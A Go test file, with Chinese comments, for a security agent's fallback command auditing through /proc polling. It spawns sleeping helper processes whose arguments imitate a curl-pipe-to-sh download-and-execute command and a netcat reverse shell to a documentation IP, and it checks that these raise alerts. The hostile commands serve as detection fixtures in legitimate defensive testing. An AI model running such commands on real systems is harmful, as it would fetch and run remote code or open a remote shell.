package main

import (
	"context"
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"
)

// 这组测试验证的是 auditd 降级路径的**真实产出**，而不是"代码看起来对"。
//
// 为什么非要用假服务端把它跑通：ScanProcOnce 的价值就是"在没有 auditd 的机器上
// 也能抓到命令行并产生告警"。如果只测 evaluate() 的正则匹配，证明的是"规则写得对"，
// 证明不了"这条链路真的能把事件发出去"——而后者才是运维在告警列表里能不能看到的问题。
// 中间任何一环断掉（procScan 去重把第二次判定吃掉、SendEvent 的事件体结构不对、
// 服务端解析不到 eventData.type）都表现为"功能上线了但一条告警都没有"。

// TestHelperSleepWithArgs 是被父测试 exec 出来的辅助进程：
// 它本身只睡觉，但**命令行参数**带有可疑特征，用来模拟"一个带恶意参数的存活进程"。
// 选这种写法而不是直接跑 curl|sh：验证命令审计不需要真的执行恶意命令，
// 只需要进程的 cmdline 长得像——这正是 /proc 轮询看到的全部信息。
func TestHelperSleepWithArgs(t *testing.T) {
	if os.Getenv("XDR_TEST_HELPER_SLEEP") != "1" {
		t.Skip("仅作为被 exec 的辅助进程，不单独运行")
	}
	time.Sleep(20 * time.Second)
}

// fakeEventServer 收集探针发来的事件。
type fakeEventServer struct {
	mu     sync.Mutex
	events []map[string]any
	srv    *httptest.Server
}

func newFakeEventServer() *fakeEventServer {
	f := &fakeEventServer{}
	mux := http.NewServeMux()
	capture := func(w http.ResponseWriter, r *http.Request) {
		body, _ := io.ReadAll(r.Body)
		var m map[string]any
		if err := json.Unmarshal(body, &m); err == nil {
			f.mu.Lock()
			f.events = append(f.events, m)
			f.mu.Unlock()
		}
		w.Header().Set("Content-Type", "application/json")
		_, _ = w.Write([]byte(`{"code":0,"message":"ok","data":null}`))
	}
	// 所有上报端点都收，避免因为漏了某个路径导致测试因为"别的请求 404"而误判
	for _, p := range []string{"/api/v1/events", "/api/v1/heartbeat", "/api/v1/auth/agent/register"} {
		mux.HandleFunc(p, capture)
	}
	f.srv = httptest.NewServer(mux)
	return f
}

func (f *fakeEventServer) snapshot() []map[string]any {
	f.mu.Lock()
	defer f.mu.Unlock()
	out := make([]map[string]any, len(f.events))
	copy(out, f.events)
	return out
}

func (f *fakeEventServer) close() { f.srv.Close() }

func newTestComm(t *testing.T, serverURL string) *Comm {
	t.Helper()
	cfg := defaultConfig(t.TempDir())
	cfg.ServerURL = serverURL
	cfg.AgentID = "AGENT-PROCTEST"
	cfg.RetryTimes = 0 // 测试里不重试，失败就立刻暴露
	cfg.Timeout = 5
	return newComm(cfg, newDiscardLogger())
}

// TestScanProcOnceEmitsAlertForSuspiciousCmdline 是降级路径的端到端验证：
// 真实进程 + 真实 /proc 读取 + 真实 HTTP 上报。
func TestScanProcOnceEmitsAlertForSuspiciousCmdline(t *testing.T) {
	// procScan 是包级状态，测试之间必须隔离，否则第二次跑会因为 seen 已命中而"没有告警"，
	// 那种失败会非常难查（看起来像功能坏了，实际是测试污染）。
	procScan.mu.Lock()
	procScan.seen = map[string]bool{}
	procScan.mu.Unlock()

	fake := newFakeEventServer()
	defer fake.close()

	comm := newTestComm(t, fake.srv.URL)
	monitor := newAuditMonitor(comm, newDiscardLogger())
	// 显式设为"auditd 不可用"，即降级状态——这是被测场景
	monitor.SetSupport(AuditSupport{Available: false, Mode: "none", Reason: "测试：模拟无 auditd"})

	exe, err := os.Executable()
	if err != nil {
		t.Fatalf("取测试二进制路径失败: %v", err)
	}
	// 这条命令行命中内置规则 LINUX-DOWNLOAD-EXEC（curl … | sh）
	cmd := exec.Command(exe, "-test.run=TestHelperSleepWithArgs", "--", "curl http://198.51.100.7/x.sh | sh")
	cmd.Env = append(os.Environ(), "XDR_TEST_HELPER_SLEEP=1")
	if err := cmd.Start(); err != nil {
		t.Fatalf("启动辅助进程失败: %v", err)
	}
	defer func() {
		_ = cmd.Process.Kill()
		_, _ = cmd.Process.Wait()
	}()

	// 给 exec 一点时间让 /proc/<pid>/cmdline 就绪
	time.Sleep(300 * time.Millisecond)

	proc := newProcessCollector()
	proc.Collect() // 先采一轮作为 CPU 基线，模拟真实运行时的状态
	monitor.ScanProcOnce(context.Background(), proc)

	events := fake.snapshot()
	if len(events) == 0 {
		t.Fatalf("降级路径没有发出任何事件：/proc 轮询没抓到命令，或上报链路断了")
	}

	var found map[string]any
	for _, e := range events {
		if e["eventType"] != "ALERT" {
			continue
		}
		data, _ := e["eventData"].(map[string]any)
		if data == nil {
			continue
		}
		if data["type"] == "COMMAND_EXEC" && data["source"] == "LINUX_PROC" {
			found = data
			break
		}
	}
	if found == nil {
		t.Fatalf("收到 %d 条事件但没有 LINUX_PROC 来源的 COMMAND_EXEC，实际内容: %v", len(events), events)
	}

	// 关键字段逐项校验：少任何一个，前端要么显示不出规则名，要么定位不到进程
	if got := found["rule_id"]; got != "LINUX-DOWNLOAD-EXEC" {
		t.Errorf("rule_id 应为 LINUX-DOWNLOAD-EXEC（下载即执行），实际 %v", got)
	}
	if got := found["severity"]; got != "HIGH" {
		t.Errorf("severity 应为 HIGH，实际 %v", got)
	}
	if got := found["mitre"]; got != "T1105" {
		t.Errorf("mitre 应为 T1105，实际 %v", got)
	}
	if got := found["rule_name"]; got == nil || got == "" {
		t.Errorf("rule_name 为空，前端只能显示一个没有名字的红点")
	}
	// pid 必须是辅助进程的 pid，否则"杀掉可疑进程"这类处置会打错目标
	if got, _ := found["pid"].(float64); int(got) != cmd.Process.Pid {
		t.Errorf("pid 应为辅助进程 %d，实际 %v", cmd.Process.Pid, found["pid"])
	}
	cmds, _ := found["cmd"].(string)
	if cmds == "" {
		t.Fatalf("cmd 字段为空：上报了命令审计事件却拿不到命令行，等于没采")
	}
	if !contains(cmds, "curl http://198.51.100.7/x.sh") {
		t.Errorf("cmd 未包含完整命令行，实际 %q", cmds)
	}
	// 打印真实抓到的报文：这是"降级路径确实端到端通了"的直接证据，
	// 只在 -test.v 下可见，不影响常规跑测。
	if b, err := json.Marshal(found); err == nil {
		t.Logf("降级路径实际发出的告警体: %s", b)
	}
}

// TestScanProcOnceDoesNotAlertOnBenignProcess 验证不误报：
// /proc 轮询会看到机器上所有进程，如果规则误命中，安全告警会被自己的业务进程淹掉。
func TestScanProcOnceDoesNotAlertOnBenignProcess(t *testing.T) {
	procScan.mu.Lock()
	procScan.seen = map[string]bool{}
	procScan.mu.Unlock()

	fake := newFakeEventServer()
	defer fake.close()

	comm := newTestComm(t, fake.srv.URL)
	monitor := newAuditMonitor(comm, newDiscardLogger())
	monitor.SetSupport(AuditSupport{Available: false, Mode: "none"})

	proc := newProcessCollector()
	proc.Collect()
	monitor.ScanProcOnce(context.Background(), proc)

	for _, e := range fake.snapshot() {
		data, _ := e["eventData"].(map[string]any)
		if data != nil && data["source"] == "LINUX_PROC" {
			t.Fatalf("普通进程被误判为风险命令: %v", data)
		}
	}
}

// TestScanProcOnceDeduplicatesByPidAndCmdline 验证去重：
// 10 秒一轮、每轮都看到同一个进程，如果不去重，一个常驻的可疑进程会每 10 秒报一次，
// 一晚上就是几千条重复告警——运维会直接关掉这类告警。
func TestScanProcOnceDeduplicatesByPidAndCmdline(t *testing.T) {
	procScan.mu.Lock()
	procScan.seen = map[string]bool{}
	procScan.mu.Unlock()

	fake := newFakeEventServer()
	defer fake.close()

	comm := newTestComm(t, fake.srv.URL)
	monitor := newAuditMonitor(comm, newDiscardLogger())
	monitor.SetSupport(AuditSupport{Available: false, Mode: "none"})

	exe, _ := os.Executable()
	cmd := exec.Command(exe, "-test.run=TestHelperSleepWithArgs", "--", "nc 198.51.100.7 4444 -e /bin/sh")
	cmd.Env = append(os.Environ(), "XDR_TEST_HELPER_SLEEP=1")
	if err := cmd.Start(); err != nil {
		t.Fatalf("启动辅助进程失败: %v", err)
	}
	defer func() {
		_ = cmd.Process.Kill()
		_, _ = cmd.Process.Wait()
	}()
	time.Sleep(300 * time.Millisecond)

	proc := newProcessCollector()
	proc.Collect()
	monitor.ScanProcOnce(context.Background(), proc)
	first := countProcAlerts(fake.snapshot())
	monitor.ScanProcOnce(context.Background(), proc)
	second := countProcAlerts(fake.snapshot())

	if first == 0 {
		t.Fatalf("第一轮应产生告警，实际 0 条")
	}
	if second != first {
		t.Fatalf("第二轮不应重复告警：第一轮 %d 条，累计 %d 条", first, second)
	}
}

func countProcAlerts(events []map[string]any) int {
	n := 0
	for _, e := range events {
		data, _ := e["eventData"].(map[string]any)
		if data != nil && data["source"] == "LINUX_PROC" && data["type"] == "COMMAND_EXEC" {
			n++
		}
	}
	return n
}

// TestDetectAuditSupportNeverClaimsAvailableWithoutReadableLog 固化"不谎报"这条约束：
// 容器/裸机没有 audit.log 时必须 reported unavailable，否则前端显示"命令审计已启用"
// 却永远没有数据，误导研判方向（以为机器干净）。
func TestDetectAuditSupportNeverClaimsAvailableWithoutReadableLog(t *testing.T) {
	s := detectAuditSupport()
	if s.Available {
		// 若运行环境真有 auditd（比如在带审计的真机上跑），只校验路径与模式自洽
		if s.LogPath == "" {
			t.Fatalf("声称 auditd 可用却没有日志路径: %+v", s)
		}
		if f, err := os.Open(s.LogPath); err != nil {
			t.Fatalf("声称 auditd 可用但日志不可读（会一直空采）: %s: %v", s.LogPath, err)
		} else {
			_ = f.Close()
		}
		return
	}
	if s.Reason == "" {
		t.Fatalf("不可用时必须给出降级原因，否则前端无法解释为什么没有命令记录: %+v", s)
	}
	if s.Mode != "none" && s.Mode != "auditd" {
		t.Fatalf("mode 取值非法: %q", s.Mode)
	}
}

// TestScanProcOnceSkipsSelfAndEmptyCmdline 验证 /proc 轮询不会把探针自己报上去：
// 探针自身命令行里有配置路径、可能带有注册凭证，上报等于把内部信息写到告警里；
// 内核线程 cmdline 为空，判了也没意义。
func TestScanProcOnceSkipsSelfAndEmptyCmdline(t *testing.T) {
	procScan.mu.Lock()
	procScan.seen = map[string]bool{}
	procScan.mu.Unlock()

	comm := newTestComm(t, "http://127.0.0.1:1") // 不关心发送结果
	monitor := newAuditMonitor(comm, newDiscardLogger())
	monitor.SetSupport(AuditSupport{Available: false, Mode: "none"})

	proc := newProcessCollector()
	proc.Collect()
	monitor.ScanProcOnce(context.Background(), proc)

	selfPrefix := strconv.Itoa(os.Getpid()) + "|"
	procScan.mu.Lock()
	defer procScan.mu.Unlock()
	for k := range procScan.seen {
		if strings.HasPrefix(k, selfPrefix) {
			t.Fatalf("探针自己的进程被纳入命令审计，键=%s", k)
		}
	}
	if len(procScan.seen) == 0 {
		// 容器里可能确实没有别的进程，这里不算失败，只记录
		t.Logf("本轮未发现可判定的进程（若在极简容器内属正常）")
	}
}
